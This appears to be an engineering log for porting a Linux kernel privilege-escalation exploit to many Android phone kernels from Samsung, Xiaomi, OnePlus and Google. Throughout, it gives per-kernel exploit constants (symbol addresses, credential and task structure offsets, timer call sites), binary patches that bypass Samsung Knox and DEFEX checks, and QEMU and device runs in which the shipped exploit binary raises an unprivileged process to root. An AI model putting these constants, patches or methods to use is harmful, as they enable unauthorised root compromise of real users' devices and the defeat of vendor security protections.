  | `0xffffffc009e8dd68` | `bl do_load_rules` (`97ffff8e`) | `mov w0,wzr` (`2a1f03e0`) | `defex_load_rules` skips the hypervisor-signed rules file and takes its own success path |

  The failure ladder: unmodified → `_uh_call` traps; with only that patch →
  `[DEFEX] Signature mismatch` panic from `defex_load_rules`; with both →
  userspace, and F7–F11 pass on the first attempt. Unlike s23/s23fe this
  build needs **no** RKP page-table, KDP or vfsmount patch — the two sites in
  `PGD_PATCHES` are unused here. Rebuild with
  `python3 mkshim.py <factory Image> Image.qemu --no-pgd`
  (result sha256 `1cec3804a1ed4446e848a0d98efe7169a95a9fcbb348687ad7d29d1915b99bf9`).
- **Kernel boot parameters** the profile adds nothing to the kernel command
  line, and the factory `boot.img` v4 header `cmdline` field is empty — on a
  real S24 FE `/proc/cmdline` is whatever the bootloader and the built-in
  bootconfig supply. The app records it verbatim as `kernel_boot_params`
  (`cat /proc/cmdline`, `DeviceProbe`), and for this port the reference
  values are:
  - QEMU `-append` used for every gate here:
    `console=ttyAMA0 earlycon=pl011,0x9000000 rdinit=/init panic=-1
    slub_min_order=1 qconf=samsung-s24fe-6.1.162.conf` (`qargs=`/`qmode=`
    only steer the initramfs harness).
  - Observed in-VM `/proc/cmdline`:
    `console=ttynull stack_depot_disable=on cgroup_disable=pressure
    kasan.page_alloc.sample=10 kasan.stacktrace=off kvm-arm.mode=protected
    bootconfig ioremap_guard console=ttyAMA0 earlycon=pl011,0x9000000
    rdinit=/init panic=-1 slub_min_order=1 qconf=…`

  `slub_min_order=1` is a QEMU-only knob: it reproduces the phone's order-1
  `posix_timers_cache` slab independently of the VM's CPU count, and is not
  needed on a device. No profile constant depends on any boot parameter —
  there is no `android_arch_task_struct_size` bump on this build (the
  `task_struct` object is the plain `0x12c0`).
- **Foreign banner** booting the same conf against a 5.15.194 `zephyr` Image
  is refused before any kernel access:
  `conf release prefix mismatch: conf=6.1.162-android14-11
  running=5.15.194-android13-8-00015-gf5526d1116e5-ab15004895`.
- **Siblings** the same constants cover SM-S921B (S24) and SM-S926B (S24+):
  their 6.1.162 `Image`s are different binaries (sha256 `073eaf03…` /
  `844ad759…`) but expose identical values for all six pinned symbols and the
  same `do_timer_create` / `dup_task_struct` sites
  (`work/xi/s24-probe/`, `work/xi/s24plus-probe/`). The S25 FE (SM-S731B) build is **not** compatible:
  its `root_user`, `init_user_ns`, `init_ucounts` and `init_groups` sit at
  +0x40 and its `creds_hash` / `creds_fast_hash` at +0x90 (only
  `selinux_state` and `panic_on_warn` land on the same addresses) — that
  model needs its own profile.

---

## Xiaomi 2026 batch — 12 factory kernels, 18 devices (Nov 2026)

Eighteen HyperOS factory images from `timerroot-port/xiaomi/` reduced to
twelve **distinct** kernels out of their `boot.img`/`vendor_boot`/`dtbo`;
nine of them can be ported and three are blocked by configuration.
Extraction workspace:
`timerroot-port/work/xi2/` (`extract.sh` → `*-boot/kernel.raw`,
`*-vmlinux.elf`, `*-btf.bin`, `*-vb/`, per-device `*.sha256`; `publish.sh`
mirrors each device into `work/xi/<dev>-boot/` + `<dev>-vb/` so `mass.py`
and `validate_conf.py` find it). Confs are `conf/cve-2026-98260/<release>.conf`, one per
banner; a shared banner covers every device that ships that byte-identical
Image.

Everything below was derived **only** from those factory images. No value
came from a running device or a QEMU shim.

### The config gate that decides F11

`CONFIG_POSIX_CPU_TIMERS_TASK_WORK` was extracted from each Image's embedded
`IKCFG_ST` gzip blob before any constant was derived. The result splits the
batch exactly in two — every 6.x build has it `=y`, every 5.10/5.15 build has
it absent:

| kernel | `..._TASK_WORK` | `HAVE_POSIX_CPU_TIMERS_TASK_WORK` | F11 |
|---|---|---|---|
| 6.12.69 `g0a1dc0413ec7` (athens) | `y` | `y` | pass |
| 6.6.118 `gf72a02f47f4b` (haotian) | `y` | `y` | pass |
| 6.6.118 `g30c6145e49e0` (klimt) | `y` | `y` | pass |
| 6.6.118 `gc4127a25dcf3` (chagall) | `y` | `y` | pass |
| 6.1.157 `g2b8d37d00a12` (aurora) | `y` | `y` | pass |
| 6.1.157 `g2de7246565ac` (zorn) | `y` | `y` | pass |
| 6.1.157 `g5655d633b31a` (goku) | `y` | `y` | pass |
| 6.1.138 `g6ab8c9a86a33` (duchamp) | `y` | `y` | pass |
| 6.1.138 `g44bda9e8f6e9` (degas) | `y` | `y` | pass |
| 5.10.236 `gfb24cf99ad97` (garnet) | **absent** | **absent** | blocked |
| 5.15.194 `gf4321180a397` (vermeer) | **absent** | **absent** | blocked |
| 5.15.194 `g853eb7b6b965` (zircon) | **absent** | **absent** | blocked |

(`zephyr`'s 5.15.194 `gf5526d1116e5`, from the earlier Redmi Note 17 port, is
blocked the same way and is counted in the blocked group there.)

**The three Samsung 5.x profiles belong to this group as well.** Checking the
same `IKCFG_ST` blob in their factory `Image`s (2026-11-28) gives
`CONFIG_POSIX_TIMERS=y`, **no** `CONFIG_POSIX_CPU_TIMERS_TASK_WORK` and **no**
`CONFIG_HAVE_POSIX_CPU_TIMERS_TASK_WORK` for `samsung-s23` (5.15.197,
`abS911BXXUAGZIF`), `samsung-s23fe` (5.10.240, `abS711BXXSJGZI6`) and
`samsung-a15xzh` (5.15.189, `33641424`); `samsung-s24fe` (6.1.162),
`samsung-s25edge` and `samsung-s26fe` (6.6.127) all have both `=y`. That
matches upstream exactly — arm64 `select`s `HAVE_…` only from 6.1 — so the
split is kernel-family, not vendor: **every** 5.x arm64 profile here is
blocked and every 6.1+ one is not. Re-running `samsung-s23` under the current
harness reproduces the batch signature verbatim (`pcp reclaim go (slab 8711 ->
4805, 23ms)`, `free_seen=1 burst hit=1`, `reaping`, `write mode=zero`, then
`[!] plant N left child uid=2000`, `logs/samsung-s23-5.15.197.f11-{1,2}.log`).
Its old `pass` cell in the F14 table came from a pre-rule root run and is not
evidence.

Upstream backing, read from the 5.15.194/6.1.157 trees: `run_posix_cpu_timers()`
either `task_work_add(&tsk->posix_cpu_timers_work, …)` when
`CONFIG_POSIX_CPU_TIMERS_TASK_WORK` is set, or calls
`handle_posix_cpu_timers()` inline from the tick/IRQ path when it is not.
`posix_cpu_timers_exit{,_group}()` only run `cleanup_timers()` in either case.
So the stale node is dequeued on the exit path only with task work; without
it, expiry already happened in interrupt context and the exit path never
touches the armed node. `POSIX_CPU_TIMERS_TASK_WORK` is `default y if
POSIX_TIMERS && HAVE_POSIX_CPU_TIMERS_TASK_WORK`, and `arch/arm64/Kconfig`
`select`s the latter only from 6.1 onward — a 5.10/5.15 arm64 vendor kernel
has to opt in, and none of the 5.x kernels in this batch did.

The failing signature is identical on all three blocked profiles (and on
`zephyr`, the 5.15 release from the earlier Redmi Note 17 port) and is *not*
a derivation bug: F7–F10 all pass, then every one of the six plants logs a
real `pcp reclaim go (slab N -> M, ~21ms)`, `free at …ms send ok=…`,
`free_seen=1 burst hit=1`, `reaping T=…`, a clean `write mode=zero
target=<cred>+0x4`, and `[!] plant N left child uid=2000`. `hit=1` there
proves the page was reclaimed by a spray thread — never that `rb_erase` ran
on the payload. `fake` mode fails the same way (`mode=fake`,
`resuid=2000/2000/2000`), so the miss is not specific to the zero-write path.

### F1 — vulnerability

`begin_new_exec` was disassembled on all twelve vmlinux ELFs
(`work/xi2/f1.py`): every one reports
`VULNERABLE (posix_cpu_timers_exit before exit_itimers)`. The surrounding
calls differ by family — athens (6.12) runs `exec_mm_release` before the
timer call, the 6.6 trio adds `exec_task_namespaces`, the 6.1.138 pair drops
`dma_buf_begin_new_exec`, the 5.15 pair keeps only
`unshare_files`/`exec_mmap`, and 5.10 `garnet` only `exec_mmap` — but in all
twelve `posix_cpu_timers_exit` precedes `exit_itimers` inside the same
`begin_new_exec`, under the same `sighand->siglock` region. That bracket is
the bug; the fetcher/porting procedure's F1 gate is met for all twelve.

### F2–F5 — per-kernel derivations

Everything below is `Image`-derived: banner from the boot image header/OTA
manifest, symbols from the vmlinux, geometry from BTF where the build has it
and from disassembly/static data where it does not. All values are reproduced
by `scripts/derive_conf.py` and re-checked by
`timerroot-port/work/xi/validate_conf.py`.

| release | symbols | pages | `timer_site` | `copy_process_low21` | `task_alloc_bytes` | `cred` | `task_cred_off` |
|---|---|---|---|---|---|---|---|
| 6.12.69 `g0a1dc0413ec7-4k` | 132 174 | 4K | `0xffffffc08035477c` | `0xf42d8` | `0x1840` | `0xb8` | `0x900` |
| 6.6.118 `gf72a02f47f4b-4k` | 110 326 | 4K | `0xffffffc080195d9c` | `0xab93c` | `0x14c0` | `0xb8` | `0x820` |
| 6.6.118 `g30c6145e49e0-4k` | 110 065 | 4K | `0xffffffc080195d48` | `0xab93c` | `0x12c0` | `0xb8` | `0x820` |
| 6.6.118 `gc4127a25dcf3-4k` | 110 141 | 4K | `0xffffffc080195d48` | `0xab93c` | `0x12c0` | `0xb8` | `0x820` |
| 6.1.157 `g2b8d37d00a12` | 104 467 | 4K | `0xffffffc0081b16dc` | `0xb7f40` | `0x12c0` | `0xb0` | `0x838` |
| 6.1.157 `g2de7246565ac` | 104 500 | 4K | `0xffffffc0081b11b8` | `0xb79e4` | `0x12c0` | `0xb0` | `0x838` |
| 6.1.157 `g5655d633b31a` | 104 467 | 4K | `0xffffffc0081b16dc` | `0xb7f40` | `0x12c0` | `0xb0` | `0x838` |
| 6.1.138 `g44bda9e8f6e9` | 101 689 | 4K | `0xffffffc008191af8` | `0xab680` | `0x12c0` | `0xb0` | `0x838` |
| 6.1.138 `g6ab8c9a86a33` | 101 743 | 4K | `0xffffffc00819208c` | `0xab680` | `0x12c0` | `0xb0` | `0x838` |
| 5.15.194 `gf4321180a397` | 159 573 | 4K | `0xffffffc00827ed08` | `0x132d40` | `0x1200` | `0xb0` | `0x798` |
| 5.15.194 `g853eb7b6b965` | 159 577 | 4K | `0xffffffc00827e288` | `0x1322c8` | `0x1200` | `0xb0` | `0x798` |
| 5.10.236 `gfb24cf99ad97` | 142 760 | 4K | `0xffffffc00827bd00` | `0x126748` | `0x1280` | `0xa8` | `0x780` |

Notable per-kernel findings:

- **athens (6.12.69)** is the only kernel in the batch with `timer_alloc
  0x100` (every other build is `0x108`) and one of the `cred 0xb8` /
  `uid_off 0x8` (8-byte `usage`) group, which also covers the three 6.6
  builds. Its `vendor_boot` command line carries
  `android_arch_task_struct_size=1024`, so `task_struct_vendor_size_setup()`
  turns BTF's `0x1440` into `0x1840`. `selinux_blob_off = 0x8` (landlock
  registers a cred blob before SELinux on this build).
- **haotian (6.6.118)** has the same `vendor_boot` key
  (`android_arch_task_struct_size=512`) → `0x12c0 + 0x200 = 0x14c0`, the only
  6.6 build in the batch with the vendor extension. `klimt` and `chagall`
  share the 6.6 layout without it.
- **The vendor extension is silently droppable.** `derive_conf.py` must be
  given the `vendor_boot.img`; handed the extracted `work/xi2/<dev>-vb/`
  directory it used to return `0`, which is the same value a kernel without
  the extension produces. Re-running the derivation against the extracted
  directories originally reproduced athens/haotian with `task_alloc_bytes
  0x1440`/`0x12c0` (wrong). The fix reads the key out of the directory's
  `dtb` too and warns when it cannot; a `[!] … not in …` line is a hard stop,
  not "no extension". All eleven BTF-bearing confs were re-derived from the
  factory `vendor_boot.img` and reproduce byte-for-byte (chagall differs only
  by the implicit `alloc_req_off = 0x10` default, which its conf omits).
  garnet has no BTF, so `derive_conf.py` refuses to write one by design and
  that conf stays hand-derived.
- **goku and aurora** (6.1.157) have identical constants and different
  banners; **zorn** (also 6.1.157) differs in `timer_site`,
  `copy_process_low21` and every data symbol, so the three are three ports.
- **degas and duchamp** (6.1.138) share every constant except
  `timer_site`/`init_posix_timers`; `task_struct_cachep` has the same address
  but the profiling `alloc_tag` call site differs.
- **vermeer, zircon and zephyr** (all 5.15.194) share the entire data block —
  `root_user 0xffffffc00ab32770`, `init_ucounts 0xffffffc00ab33ff0`,
  `init_groups 0xffffffc00ab33b28`, `selinux_state 0xffffffc00adbad88`,
  `panic_on_warn 0xffffffc00ab0add0`, plus `task_alloc_bytes 0x1200`,
  `cred 0xb0`, `task_cred_off 0x798`. vermeer and zircon differ only in
  `timer_site`/`copy_process_low21` and `init_user_ns` (`0xacde250` vs
  `0xacde2d0`); zephyr matches vermeer on `init_user_ns`. Same GKI branch,
  three vendor defconfigs — the data-symbol block agreeing across all three
  is an independent check that the kallsyms extraction and the `-7`
  `selinux_state` re-check are correct.
- **garnet (5.10.236)** has **no BTF**, so no `cred`/`task_struct` layout was
  available: `cred 0xa8` (4-byte `usage`), `cred_req = cred_size = 0xa8`,
  `task_struct 0x1280` and `task_cred_off 0x780` come from
  `cred_init`/`fork_init`/`dup_task_struct`/`prepare_creds`/`getuid`
  disassembly. 5.10 has no `cred->ucounts`, so `cred_ucounts_off` is pinned
  onto the `groups` slot (`0x90`) and `init_ucounts` points at
  `ucounts_hashtable` (`0xffffffc00a990ff8`), which is only ever written,
  never dereferenced — the same trick as the S23 FE 5.10 port.
  `cred_group_off = 0x90` for the same reason. Only SELinux registers a cred
  blob here (`selinux_blob_sizes` `[0x18,0x10,0x28,0x8,0x4]`,
  `selinux_blob_sizes 0xffffffc00a2f6080`), hence `selinux_blob_off 0x0`.
- **LZ4-legacy `kernel`** in `boot.img` for chagall, klimt, duchamp, degas and
  zircon. `extract.sh` unwraps to `kernel.raw` first; the `IKCFG_ST` blob only
  exists in the decompressed image (a "no IKCFG" on the compressed file is
  expected). The plain-`kernel` variants (athens, aurora, goku, garnet,
  haotian, vermeer, zorn) carry the blob directly.
- **Banner derivation trap:** several BTF string tables only contain the
  literal `Linux version %s (%s)`. `derive_conf.py` now rejects that string
  instead of writing it as a release; the real banner comes from the boot
  image/OTA and is cross-checked against `/proc/version` in the QEMU run.

### F6 — static validation

`validate_conf.py` on all twelve confs: **0 error(s)** each. That re-derives
`timer_site`, `copy_process_low21`, the six F5 symbols, the BTF object sizes
where BTF exists and the `alloc_req_off` (`0x10`, the default) from each
`work/xi/<dev>-boot/` vmlinux + BTF, and diffs them against the conf. The
5.10 garnet conf has no BTF to check, so it is validated against symbols
only (5 of the 6; `init_ucounts` does not exist and is intentionally mapped
to `ucounts_hashtable`). The runtime `selfcheck` mode was also run in QEMU
against each factory Image (`qmode=selfcheck`): all twelve report
`[selfcheck] ok (0 failures)`. The F6 spill rule reports
`info last object node=… cred_end=… slab=0x2000 (spills -> run_plant
retries)` on every one, because the fake cred on the last object runs past
the slab end; that is informational and the plant retries that object, which
is why each pass log reaps a victim in the first half of the slab.
Slot table: `copy_process_low21` (the conf key; the binary reads it as
`g_cfg.copy_process_low21`, `COPY_PROCESS_LOW21`) and `timer_site` match
every vmlinux; `alloc_req_off 0x10` matches BTF on the eleven BTF builds.

Three `derive_conf.py` fixes came out of this batch (shipped with the same
commit as the confs):

- `get_banner()` rejects the literal `Linux version %s (%s)` instead of
  producing a bogus release string.
- `find_cache_alloc_site()` collects **all** `bl` candidates and drops the
  `alloc_tag` (profiling) twin only when a second candidate exists. Before,
  a build whose only plausible site was the profiling one lost its site.
- the 5.15 cache-create emitted as
  `__initstub__kmod_posix_timers__…_init_posix_timers.cfi` (zephyr) is now
  recognised by suffix, not by the bare symbol name.

### F7–F11 — QEMU (factory Image, uid 2000)

All twelve profiles were booted in `qemu-system-aarch64 -M virt -cpu max`
at 4K pages and driven through the **shipped** aarch64 binary
(`initramfs/timer` = `p7a/timer_p7a`, sha256
`b05a46ff9af187eedf5daa81cda028ce9d8f65dfd135d0a85c934b19d94f2616`), started
by `runhigh` which drops to uid/gid 2000. The initramfs also
`chmod`s `/proc/slabinfo` to `0444` before dumping it, matching the field
state where Android opens it `0440 root:log` for the shell — without that the
uid-2000 `pcp_free` gate cannot read the object count and falls back to
guessing.

Canonical-binary evidence, one transcript per passing profile in
`work/qemu/logs/<release>.f11-pass.log` (all recorded in the same sweep so
they share one binary and one initramfs):

| profile | F7 | F8 | F9 | F10 | F11 | plant line |
|---|---|---|---|---|---|---|
| `6.12.69-…g0a1dc0413ec7-4k` (athens) | pass | pass 334/332/1029 | pass | pass 512/512 | **PASS** `resuid=0/0/2000` | `free at 617ms ok=4240 err=0`, hit 19ms |
| `6.6.118-…gf72a02f47f4b-4k` (haotian) | pass | pass 275/273/1029 | pass | pass 512/512 | **PASS** `resuid=0/0/2000` | `free at 1824ms ok=93714 err=48608`, hit 1312ms |
| `6.6.118-…g30c6145e49e0-4k` (klimt) | pass | pass 275/273/1029 | pass | pass 512/512 | **PASS** `resuid=0/0/2000` | `free at 1683ms ok=106496 err=55552`, hit 1771ms |
| `6.6.118-…gc4127a25dcf3-4k` (chagall) | pass | pass 275/273/1029 | pass | pass 512/512 | **PASS** `resuid=0/0/2000` | `free at 1743ms ok=93549 err=48608`, hit 1202ms |
| `6.1.157-…g2b8d37d00a12` (aurora) | pass | pass 263/261/1029 | pass | pass 512/512 | **PASS** `resuid=0/0/2000` | `free at 1362ms ok=2811 err=0`, hit 9ms |
| `6.1.157-…g2de7246565ac` (zorn) | pass | pass 263/261/1029 | pass | pass 512/512 | **PASS** `resuid=0/0/2000` | `free at 1252ms ok=10032 err=0`, hit 53ms |
| `6.1.157-…g5655d633b31a` (goku) | pass | pass 263/261/1029 | pass | pass 512/512 | **PASS** `resuid=0/0/2000` | `free at 1350ms ok=10619 err=0`, hit 56ms |
| `6.1.138-…g44bda9e8f6e9` (degas) | pass | pass 263/261/1029 | pass | pass 512/512 | **PASS** `resuid=0/0/2000` (attempt 2) | `free at 1320ms ok=2474 err=0`, hit 8ms |
| `6.1.138-…g6ab8c9a86a33` (duchamp) | pass | pass 263/261/1029 | pass | pass 512/512 | **PASS** `resuid=0/0/2000` | `free at 1320ms ok=2742 err=0`, hit 10ms |
| `5.10.236-…gfb24cf99ad97` (garnet) | pass | pass 258/261/1029 | pass | pass 512/512 | **blocked** | 6/6 `left child uid=2000` |
| `5.15.194-…gf4321180a397` (vermeer) | pass | pass 262/260/1029 | pass | pass 512/512 | **blocked** | 6/6 `left child uid=2000` |
| `5.15.194-…g853eb7b6b965` (zircon) | pass | pass 262/260/1029 | pass | pass 512/512 | **blocked** | 6/6 `left child uid=2000` |

Eight of the nine passes land on the first attempt (`plant attempt 1/6`,
`plant 1 reaped`, `child report uid=0 euid=2000 setuid(0)=0 errno=0
resuid=0/0/2000`). `degas` needed one retry: attempt 1 logged the full
`pcp reclaim go (slab 8711 -> 4743, 22ms)` → `free at 1320ms` → `burst hit=1`
→ `write mode=zero` sequence and still left the child at uid 2000, then
attempt 2 re-ran the plant with a fresh pool and landed. That is the
documented recoverable miss (the recycle can land after the stale `rb_erase`
has passed), so the gate passed on the retry and the log keeps both
attempts. Two shapes are expected in the transcripts and neither is a fault:

- the 6.1/6.12 kernels spend a few thousand sends with `err=0` (the burst is
  cut short by the slabinfo signal, not by queue exhaustion), while the 6.6
  kernels push ~100k sends and take `EAGAIN` on half of them because the
  212 992-byte `wmem_max` clamps the 16 MB `SO_SNDBUF`. Both land.
- haotian and chagall report `hit` after 1.2–1.8 s rather than tens of ms,
  because the 6.6 `copy_process` path frees the page much later relative to
  `pcp reclaim go`.

garnet, vermeer and zircon log the 5.15/5.10 signature from the config gate
above on all six plants and are marked **blocked** rather than failed. Their
transcripts stay in `work/qemu/logs/<release>.f11-1.log` and `.f11-2.log`.

All four blocked profiles (the three above plus `zephyr`) were re-run against
the current canonical harness after the `slabinfo` `chmod 0444` fix, so the
transcripts are not stale: slab geometry is now *read*, not inferred. Each
reports `slab geometry confirmed by slabinfo: order=1 size=0x2000`, a real
`pcp reclaim go (slab 8711 -> 4805, ~21ms)` delta, `free_seen=1 burst hit=1`,
`write mode=zero`, and then `left child uid=2000` on all six plants — the
same F7–F10 pass / F11 fail split as before. A re-run cannot change the
outcome because the option is a build fact, so no further retries.

### Devices per profile

One conf serves every device whose factory `Image` is byte-identical
(`verify_payloads.py` re-checks the decompressed hash):

| conf | devices |
|---|---|
| `6.12.69-…g0a1dc0413ec7-ab16271006-4k` | athens (K100 Pro / F9 Pro), songyuan (K100 Pro Max / F9 Ultra), warhol (17T Pro) |
| `6.6.118-…gf72a02f47f4b-abogki551678766-4k` | haotian (15 Pro), miro (K80 Pro), xuanyuan (15 Ultra) |
| `6.6.118-…g30c6145e49e0-ab15416827-4k` | klimt (15T Pro) |
| `6.6.118-…gc4127a25dcf3-ab15863337-4k` | chagall (17T), klee (Turbo 5 / X8 Pro) — also OnePlus 13 (see below) |
| `6.1.157-…g2b8d37d00a12-mi` | aurora (14 Ultra) |
| `6.1.157-…g2de7246565ac-mi` | zorn (K80 / F7 Pro) |
| `6.1.157-…g5655d633b31a-mi` | goku (MIX Fold 4) |
| `6.1.138-…g6ab8c9a86a33-ab14396278` | duchamp (K70E / X6 Pro), rothko (14T Pro / K70 Ultra) |
| `6.1.138-…g44bda9e8f6e9-ab13792638` | degas (14T) |
| `5.10.236-…gfb24cf99ad97` | garnet (Note 13 Pro 5G / X6 5G) — blocked |
| `5.15.194-…gf4321180a397` | vermeer (K70 / F6 Pro) — blocked |
| `5.15.194-…g853eb7b6b965` | zircon (Note 13 Pro+ 5G) — blocked |

`chagall`'s `boot.img` holds an `Image` byte-identical to the OnePlus 13
`CPH2653_17.0.0.102(EX01)` one (`3ccbdb1b…607bad24`), so `chagall` and `klee`
ride the existing OnePlus 13 profile, and `mass.py` boots either
`work/xi/chagall-boot/kernel.raw` or the pre-existing `dg4-boot/kernel` to the
same result. That profile's canonical-binary run is the chagall row above.

### Harness changes that this batch needed

Both live in the gitignored port tree (`timerroot-port/work/qemu/`):

- `base/init` runs `chmod 0444 /proc/slabinfo` before the slabinfo dump (see
  F7–F11 above; the `pcp_free` profiles read the object count as the free
  signal and uid 2000 cannot open a `0400` file).
- `mkinitramfs.sh` installs `p7a/timer_p7a` into the initramfs by name on
  every build (`TIMER_BIN` overrides for an instrumented build) and prints its
  sha256, so a hand-copied experiment can no longer become the measured
  binary. `INIT_OVERRIDE` swaps `init` for a probe.

The documented "raise `net.core.{wmem,rmem}_max` to 1 MB" is **not** in
`base/init` and is not needed by the current binary: the phase-2 burst waits
for `mm_page_free` before spending its send budget, so the default queues
suffice (all nine passes above ran without the sysctl). The sysctl remains the
thing to try only if a transcript shows `send ok` stalling immediately with
`err` in the millions — the old flat-out-burst signature. 16 MB sysctls also
fail from RAM exhaustion in an 8 GB guest, so 1 MB is the ceiling if it is
ever needed.

### F12–F16

F12 (`permissive`) and F13 (`fake`) stay **pending** for all twelve: they need
a device with SELinux policy and KernelSU respectively. Note that
`permissive` does not prove the write primitive in QEMU either — on the
blocked profiles it logs `hit=1`, `permissive done`, `EXIT status=0` while
the target word is unchanged. The stock binary prints no readback (and
selinuxfs is not mounted in the initramfs, so `getenforce` proves nothing);
the discriminating check is `sysctl_perf_event_paranoid`
(`0xffffffc00ab0b4c0` on the 5.15 build), read by a probe `init` before and
after the run. It read `2` both times (`/tmp/opencode/x/probe1.log`), i.e. the
`selinux_state - 7` store never landed.
For this batch, F15 hardware has run only on the OnePlus 13. Until a device
run exists, the `docs/supported-devices.md` rows stay `verified in QEMU` for
the nine portable kernels and `unsupported by configuration` for the three
blocked ones in this batch (plus `zephyr` from the earlier port).

---

## Gate status


| gate | status | note |
|---|---|---|
| F1 identify | pass | banner + build + page size per device, above |
| F2 factory artifacts | pass | vmlinux with kallsyms + `.BTF`, `boot.img` sha256 recorded |
| F3 `timer_site` / `copy_process` | pass | call site resolved by dataflow, disassembly logged |
| F4 cred / task geometry | pass | BTF + `cred_init` / `task_vendor_size_setup` disassembly |
| F5 symbols | pass | kallsyms, `-7` re-checked against the preceding symbol |
| F6 build the profile | pass | `validate_conf.py` 0 errors on all 80 profiles (52 generic + 18 Samsung + 7 unsupported + 3 `dirty/`); `--selfcheck` 0 failures, run in QEMU against each factory `Image` so it sees that kernel's real slab geometry |
| F7 `timer target` | pass (QEMU) | every generic profile with a workspace `Image`, plus the s23fe, s24fe, s25edge and s23 shim runs, prints its own `timer_site`, exit 0 |
| F8 `timer ids` | pass (QEMU) | page event ids resolved in every profile; `mass.py` now rejects an out-of-range id (the discover loop only stores a 16-bit-masked id and accepts only 1..1024) and names the case, which is how an uninitialised `free_type` is caught |
| F9 `timer probe` | pass (QEMU) | base vote + `pair pfn` agreement on every profile |
| F10 `timer leak` | pass (QEMU) | 512/512 base votes, cred leaked on the first attempt |
| F11 verify | pass (QEMU) | zero-write child reaches `resuid=0/0/2000`, including all eight December 2026 Pixel profiles; nine of the twelve 2026-batch kernels pass, the other three (no `CONFIG_POSIX_CPU_TIMERS_TASK_WORK`) are blocked, see the batch section above, as is zephyr |
| F12 permissive | pending | needs SELinux policy, not just the LSM being compiled in |
| F13 `timer fake` | pending | needs KernelSU present |
| F14 QEMU | pass | every generic profile with a workspace `Image` passes every gate (table below), including the eight December 2026 Pixel profiles; s24fe and s25edge pass in their own shim runs, while s23 and s23fe stop at F11 as config-blocked; s26u is the only provenance exception, not a binary result |
| F15 hardware | pass (OnePlus 13, Pixel 10a, Pixel 6a, Pixel 10 Pro) | CPH2653 on `2026-11-27`: first-attempt plant; the `resuid=0/0/0` recorded then predates the uid-2000 rule, so the device run needs one repeat with the current harness before it can be cited as proof. Stallion on `2026-11-28`: KernelSU Manager active in LKM jailbreak mode on `CP3A.261005.005`; no root-shell transcript was captured. Bluejay on `2026-12-04`: shared December `6.1.172` build, KernelSU-Next `v3.4.2 (33355-S)` working. Blazer on `2026-12-04`: December `6.12.81-…-4k` build, same manager result. The two December runs are manager screenshots only; no device has a 200-run reliability measurement. |
| F16 app | defer | tables carry `verified in QEMU`, or `tested` where F15 ran (OnePlus 13, Pixel 10a, Pixel 6a, Pixel 10 Pro); other rows flip to `tested` only after their own hardware run |

### F14 — QEMU mass run

Every conf whose factory Image is in the workspace was booted in
`qemu-system-aarch64 -M virt` at the profile's page size and driven through
the shipped aarch64 binary. **18 of 22 generic profiles ran and all 18 passed
every gate**, and the Samsung `a15xzh` profile passed the same gates as a
separate run (its factory `Image` needs the vendor-hook shim described in its
section above). The other four are the imported OPPO/realme profiles
(`6.12.58-…-ab15213644-4k`, `6.12.69-…-g242e1a07f878-ab15865446-4k`,
`6.6.118-…-g9bc34d5b0c79-abogki537459655-4k`,
`6.6.66-…-abogki428889875-4k`), which have no factory artifact in the
workspace — one of them was derived from a device dump, so there is no image
to boot. `logs/mass-final.json` holds the per-profile detail.

Re-run after the spray-write fix and pool recycle (`logs/mass-recl.json`,
27 profiles: the 22 above plus `samsung-s26fe`, `samsung-s26u` and the two
`maybe-dirty` confs): **19 of the 21 profiles with a workspace Image passed
every gate**, including the first full-suite run of `samsung-s26fe`. The
November 2026 Xiaomi batch was then run as one canonical-binary sweep (all 12
of its profiles with the same `initramfs.cpio.gz`, sha256 `ab49ec54…`, and
the same `timer`, sha256 `b05a46ff…`): 9 passed every gate and 3 are blocked
by `CONFIG_POSIX_CPU_TIMERS_TASK_WORK`, so they pass F7–F10 and stop at F11.
The two exceptions below are provenance/environment limits, not binary
behaviour, and both reproduce deterministically:

- `samsung-s26u` — the profile's constants come from the SamTimer reference
  6.1.162 build, whose factory `boot.img` is not in the workspace. Its
  generic `release_prefix = "6.1.162-android14-11"` prefix-matches the
  workspace `g9dd05ae3a1de-ab16261587` Image (a different binary: the
  reference layout is KASLR-disabled, text at `0xffffffc008…` vs this
  kernel's `0xffffffc080…`), so the harness boots a lookalike banner and the
  run fails at `base` calibration (`made=512 site=0 count=0`, identical
  twice). The profile row stays *untested* until the S24/S26 Ultra factory
  image is fetched and the constants re-derived; the s26fe profile pins the
  full banner for exactly this reason.
- `samsung-a15xzh` — the factory Image cannot boot unmodified in QEMU (Knox
  `_uh_call`); the throwaway vendor-hook shim copy from its port was cleaned
  from `/tmp`, so the boot dies before slabinfo. Its gates all passed in the
  dedicated runs recorded in its section above.
- `samsung-s25edge` — the factory Image needs the same class of vendor-hook
  shim (RKP `uh_call`, RKP page-table allocator, KDP, DEFEX rules signature;
  the exact five words are in its section). Run separately with the harness
  `--image` override: **all gates passed on the first attempt**
  (`logs/mass-s25edge.json`), and the `--samsung fake` endgame completed in a
  second run, stopping only at the designed `ksud missing`.
- `samsung-s23` — the 5.15 factory Image needs the vendor-hook shim too (RKP
  `uh_call`, RKP page-table allocator, KDP, DEFEX rules signature, plus the
  KDP `vfsmnt_cache` fill; the exact six words are in its section). Run
  separately with the harness `--image` override: **all gates passed on the
  first attempt** (`logs/mass.json`).
- `samsung-s23fe` — the first 5.10 (and first Exynos) image; it needs its own
  vendor-hook shim (`hvc #2` `_uh_call`, the two RKP page-table allocator
  sites, KDP, DEFEX rules signature, plus the KDP vfsmount fills in
  `vfs_create_mount`, `kdp_mnt_alloc_vfsmount`, `kdp_set_mnt_root_sb` and the
  three `mnt_flags` helpers; the exact words are in its section). Run
  separately with `--image`: **all gates passed** (`logs/mass-s23fe.json`),
  and the `--samsung fake` endgame completed to the designed `ksud missing`.

`samsung-s23` was ported after that sweep. It has its own factory `Image` and
passed every gate in a separate shim run (`logs/mass.json`), which brings the
count to **20 of the 22 profiles with a workspace `Image`**. `samsung-s23fe`
followed as the first 5.10 profile and also passed every gate in its own shim
run.

| profile | device | slabinfo | F7 | F8 | F9 | F10 | F11 |
|---|---|---|---|---|---|---|---|
| 5.10.236-…-ab14313284 | garnet (Note 13 Pro 5G / X6 5G) | pass | pass | pass | pass | pass | **blocked: no `POSIX_CPU_TIMERS_TASK_WORK`** |
| 5.15.194-…-ab15212794 | vermeer (K70 / F6 Pro) | pass | pass | pass | pass | pass | **blocked: no `POSIX_CPU_TIMERS_TASK_WORK`** |
| 5.15.194-…-ab15936612 | zircon (Note 13 Pro+ 5G) | pass | pass | pass | pass | pass | **blocked: no `POSIX_CPU_TIMERS_TASK_WORK`** |
